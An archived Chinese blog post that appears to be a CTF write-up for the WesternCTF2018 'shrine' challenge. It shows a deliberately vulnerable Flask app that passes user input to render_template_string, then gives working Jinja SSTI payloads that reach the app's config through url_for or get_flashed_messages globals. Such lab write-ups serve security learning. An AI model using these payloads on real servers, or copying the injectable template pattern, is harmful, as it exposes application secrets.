---
title: '[WesternCTF2018]shrine'
author: baozongwi
blog_name: baozongwi's blog
blog_url: https://baozongwi.xyz/
source_url: https://baozongwi.xyz/p/westernctf2018-shrine
published_at: '2024-08-31'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 环境变量里面有什么呢
license: 版权归原作者所有
content_hash: sha256:88b9cc9db2989f2e88c6f49090fd119870440e2411804c28709e96d70b06c8a9
---

> **原文标题**：[WesternCTF2018]shrine
> **作者 / 博客**：baozongwi（[baozongwi's blog](https://baozongwi.xyz/)）
> **原文链接**：<https://baozongwi.xyz/p/westernctf2018-shrine>
> **发布日期**：2024-08-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```python
import flask
import os

app = flask.Flask(__name__)

app.config['FLAG'] = os.environ.pop('FLAG')

@app.route('/')
def index():
    return open(__file__).read()

@app.route('/shrine/<path:shrine>')
def shrine(shrine):

    def safe_jinja(s):
        s = s.replace('(', '').replace(')', '')
        blacklist = ['config', 'self']
        return ''.join(['{{ % set {}=None%}}'.format(c) for c in blacklist]) + s

    return flask.render_template_string(safe_jinja(shrine))

if __name__ == '__main__':
    app.run(debug=True)
```

拿到源码之后很明显的`SSTI`漏洞

但是这里貌似是一个新姿势，需要了解一些知识就是

> 为了获取讯息，我们需要读取一些例如`current_app`这样的全局变量。
>
> 看了其他师傅的WP，python的沙箱逃逸这里的方法是`利用python对象之间的引用关系来调用被禁用的函数对象`。
>
> 这里有两个函数包含了`current_app`全局变量，`url_for`和`get_flashed_messages`
>
> app.config就可以直接的查阅配置信息

```
/shrine/name={{get_flashed_messages.__globals__['current_app'].config}}

/shrine/name={{url_for.__globals__['current_app'].config}}
```
